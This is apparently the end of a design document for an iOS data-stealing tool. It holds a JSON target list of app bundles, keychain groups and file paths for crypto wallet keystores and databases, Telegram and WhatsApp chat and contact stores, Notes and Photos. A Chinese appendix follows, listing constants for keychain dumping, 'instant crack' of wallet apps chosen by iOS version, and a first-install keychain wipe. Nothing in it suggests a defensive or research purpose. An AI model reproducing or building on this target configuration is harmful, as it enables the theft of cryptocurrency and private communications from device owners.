  "name": "Trust Wallet",
  "keychain_group": "",
  "files": [
   "Library/Preferences/com.sixdays.trust.plist"
  ],
  "dirs": [
   "Documents/keystore/",
   "Documents/temp-cloud-keystore"
  ]
 },
 {
  "bundle": "com.wallet.crypto.trustapp",
  "name": "Trust Wallet",
  "keychain_group": "",
  "files": [
   "Library/Preferences/com.sixdays.trust.plist"
  ],
  "dirs": [
   "Documents/keystore/",
   "Documents/temp-cloud-keystore"
  ]
 },
 {
  "bundle": "im.token.app",
  "name": "imToken",
  "keychain_group": "",
  "files": [],
  "dirs": [
   "Documents/walletsV2/",
   "Library/Application Support/im.token.app/RCTAsyncLocalStorage_V1/"
  ]
 },
 {
  "bundle": "com.global.wallet.ios",
  "name": "TokenPocket",
  "keychain_group": "",
  "files": [
   "Documents/db/main.sqlite3",
   "Documents/db/main.sqlite3-wal",
   "Documents/db/main.sqlite3-shm"
  ],
  "dirs": [
   "Documents/F4SeCyr/"
  ]
 },
 {
  "bundle": "vip.mytokenpocket",
  "name": "TokenPocket",
  "keychain_group": "",
  "files": [
   "Documents/db/main.sqlite3",
   "Documents/db/main.sqlite3-wal",
   "Documents/db/main.sqlite3-shm"
  ],
  "dirs": [
   "Documents/F4SeCyr/"
  ]
 },
 {
  "bundle": "pro.tokenpocket.tp",
  "name": "TokenPocket",
  "keychain_group": "",
  "files": [
   "Documents/db/main.sqlite3",
   "Documents/db/main.sqlite3-wal",
   "Documents/db/main.sqlite3-shm"
  ],
  "dirs": [
   "Documents/F4SeCyr/"
  ]
 },
 {
  "bundle": "com.tokenpocket.ios",
  "name": "TokenPocket",
  "keychain_group": "",
  "files": [
   "Documents/db/main.sqlite3",
   "Documents/db/main.sqlite3-wal",
   "Documents/db/main.sqlite3-shm"
  ],
  "dirs": [
   "Documents/F4SeCyr/"
  ]
 },
 {
  "bundle": "com.tokenpocket.wallet",
  "name": "TokenPocket",
  "keychain_group": "",
  "files": [
   "Documents/db/main.sqlite3",
   "Documents/db/main.sqlite3-wal",
   "Documents/db/main.sqlite3-shm"
  ],
  "dirs": [
   "Documents/F4SeCyr/"
  ]
 },
 {
  "bundle": "com.tp.wallet",
  "name": "TokenPocket",
  "keychain_group": "",
  "files": [
   "Documents/db/main.sqlite3",
   "Documents/db/main.sqlite3-wal",
   "Documents/db/main.sqlite3-shm"
  ],
  "dirs": [
   "Documents/F4SeCyr/"
  ]
 },
 {
  "bundle": "com.tronlink.hdwallet",
  "name": "TronLink",
  "keychain_group": "",
  "files": [
   "Documents/TronLinkData.sqlite",
   "Documents/TronLinkData.sqlite-wal",
   "Documents/TronLinkData.sqlite-shm",
   "Documents/TronLinkGRDBData.sqlite",
   "Documents/TronLinkGRDBData.sqlite-wal",
   "Documents/TronLinkGRDBData.sqlite-shm"
  ],
  "dirs": [
   "Documents/keystore"
  ]
 },
 {
  "bundle": "com.tronlink.wallet",
  "name": "TronLink",
  "keychain_group": "",
  "files": [
   "Documents/TronLinkData.sqlite",
   "Documents/TronLinkData.sqlite-wal",
   "Documents/TronLinkData.sqlite-shm",
   "Documents/TronLinkGRDBData.sqlite",
   "Documents/TronLinkGRDBData.sqlite-wal",
   "Documents/TronLinkGRDBData.sqlite-shm"
  ],
  "dirs": [
   "Documents/keystore"
  ]
 },
 {
  "bundle": "com.okex.OKExAppstoreFull",
  "name": "OKX",
  "keychain_group": "",
  "files": [
   "Documents/wallet",
   "Documents/wallet-wal",
   "Documents/wallet-shm"
  ],
  "dirs": [
   "Documents",
   "Library/Application Support"
  ]
 },
 {
  "bundle": "com.okex.okexwallet",
  "name": "OKX",
  "keychain_group": "",
  "files": [
   "Documents/wallet",
   "Documents/wallet-wal",
   "Documents/wallet-shm"
  ],
  "dirs": [
   "Documents",
   "Library/Application Support"
  ]
 },
 {
  "bundle": "com.okx.wallet",
  "name": "OKX Wallet",
  "keychain_group": "",
  "files": [
   "Documents/wallet",
   "Documents/wallet-wal",
   "Documents/wallet-shm"
  ],
  "dirs": [
   "Documents",
   "Library/Application Support"
  ]
 },
 {
  "bundle": "com.bitpie.wallet",
  "name": "Bitpie",
  "keychain_group": "",
  "files": [
   "/"
  ],
  "dirs": []
 },
 {
  "bundle": "com.bitpie.wallet.pro",
  "name": "Bitpie",
  "keychain_group": "",
  "files": [
   "Library/bcoins.sqlite",
   "Library/baddresses.sqlite"
  ],
  "dirs": []
 },
 {
  "bundle": "group.com.apple.notes",
  "name": "Apple 备忘录（整容器）",
  "keychain_group": "",
  "files": [
   "NoteStore.sqlite",
   "NoteStore.sqlite-wal",
   "NoteStore.sqlite-shm"
  ],
  "dirs": [
   "Accounts",
   "Media"
  ]
 },
 {
  "bundle": "group.ph.telegra.Telegraph",
  "name": "TG",
  "keychain_group": "ph.telegra.Telegraph",
  "files": [
   "postbox/postbox.sqlite",
   "postbox/postbox.sqlite-wal",
   "postbox/postbox.sqlite-shm"
  ],
  "dirs": [
   "telegram-data/"
  ]
 },
 {
  "bundle": "ph.telegra.Telegraph",
  "name": "TG（App容器）",
  "keychain_group": "ph.telegra.Telegraph",
  "files": [],
  "dirs": [
   "Documents/",
   "telegram-data/",
   "Library/Application Support/"
  ]
 },
 {
  "bundle": "group.net.whatsapp.WhatsApp.shared",
  "name": "WS",
  "keychain_group": "net.whatsapp.WhatsApp",
  "files": [
   "ChatStorage.sqlite",
   "ChatStorage.sqlite-wal",
   "ChatStorage.sqlite-shm",
   "ContactsV2.sqlite",
   "ContactsV2.sqlite-wal",
   "ContactsV2.sqlite-shm"
  ],
  "dirs": []
 },
 {
  "bundle": "group.net.whatsapp.WhatsAppSMB.shared",
  "name": "WS Business",
  "keychain_group": "net.whatsapp.WhatsAppSMB",
  "files": [
   "ChatStorage.sqlite",
   "ChatStorage.sqlite-wal",
   "ChatStorage.sqlite-shm",
   "ContactsV2.sqlite",
   "ContactsV2.sqlite-wal",
   "ContactsV2.sqlite-shm"
  ],
  "dirs": []
 },
 {
  "bundle": "net.whatsapp.WhatsApp",
  "name": "WS（App容器）",
  "keychain_group": "net.whatsapp.WhatsApp",
  "files": [
   "Documents/ChatStorage.sqlite",
   "Documents/ChatStorage.sqlite-wal",
   "Documents/ChatStorage.sqlite-shm",
   "Documents/ContactsV2.sqlite",
   "Documents/ContactsV2.sqlite-wal",
   "Documents/ContactsV2.sqlite-shm"
  ],
  "dirs": []
 },
 {
  "bundle": "net.whatsapp.WhatsAppSMB",
  "name": "WS Business（App容器）",
  "keychain_group": "net.whatsapp.WhatsAppSMB",
  "files": [
   "Documents/ChatStorage.sqlite-wal",
   "Documents/ChatStorage.sqlite-shm",
   "Documents/ContactsV2.sqlite",
   "Documents/ContactsV2.sqlite-wal",
   "Documents/ContactsV2.sqlite-shm"
  ],
  "dirs": [
   "Documents",
   "Library/Preferences",
   "Library/Application Support"
  ]
 },
 {
  "bundle": "com.apple.mobileslideshow",
  "name": "相册（仅索引）",
  "keychain_group": "",
  "files": [
   "Media/PhotoData/Photos.sqlite",
   "Media/PhotoData/Photos.sqlite-wal",
   "Media/PhotoData/Photos.sqlite-shm"
  ],
  "dirs": []
 },
 {
  "bundle": "com.ownbook.notes",
  "name": "Ownbook Notes",
  "keychain_group": "",
  "files": [
   "NoteStore.sqlite",
   "NoteStore.sqlite-wal",
   "NoteStore.sqlite-shm"
  ],
  "dirs": [
   "Documents"
  ]
 },
 {
  "bundle": "com.apple.mobilenotes",
  "name": "com.apple.mobilenotes",
  "keychain_group": "",
  "files": [
   "NoteStore.sqlite",
   "NoteStore.sqlite-wal",
   "NoteStore.sqlite-shm"
  ],
  "dirs": [
   "Documents"
  ]
 },
 {
  "bundle": "com.jbig.tonkeeper",
  "name": "Tonkeeper",
  "keychain_group": "",
  "files": [
   "/"
  ],
  "dirs": []
 },
 {
  "bundle": "com.tonkeeper.ios",
  "name": "Tonkeeper",
  "keychain_group": "",
  "files": [
   "/"
  ],
  "dirs": []
 },
 {
  "bundle": "org.tonkeeper.ios",
  "name": "Tonkeeper",
  "keychain_group": "",
  "files": [
   "/"
  ],
  "dirs": []
 },
 {
  "bundle": "coin98.crypto.finance.insights",
  "name": "Coin98",
  "keychain_group": "",
  "files": [
   "/"
  ],
  "dirs": []
 },
 {
  "bundle": "com.coin98.app",
  "name": "Coin98",
  "keychain_group": "",
  "files": [
   "/"
  ],
  "dirs": []
 },
 {
  "bundle": "com.phantom.Phantom",
  "name": "Phantom",
  "keychain_group": "",
  "files": [
   "/"
  ],
  "dirs": []
 }
]
```

## 附录 C：关键常量
- 客户端：`LegacyTraceGate.legacyCutoffVersion="26.1.0"`；`shouldRunLegacyBinaries = < (26,1,0)`；
- 客户端：`PhotoLibraryGate.enabled = major > 27 || (major==27 && minor>=2)`；`MediaPathCollector.exportsImages = major==27 && minor>=2 || >27`；
- 客户端：`KeychainDumpRunner` 仅 `major==26`；`HotdogCarrierSetup` 8s 启动；`LegacyFreshReset` 首次安装清 keychain；
- 服务端：`ISLegacyCollectDevice <26.1.0`；`LEGACY_COLLECT_ITEMS` 13 项；`INSTANT_CRACK_MAX_IOS='26.1'`；`INSTANT_CRACK_BUNDLES=[coin98, uniswap, trust, bitpie, tonkeeper]`；`CRACK_STATE_VERSION=4`；`SCAN_MAX_ENTRIES=40`；`configVersion` 默认 1.0.0 → 老设备回 `20261229legacy1`。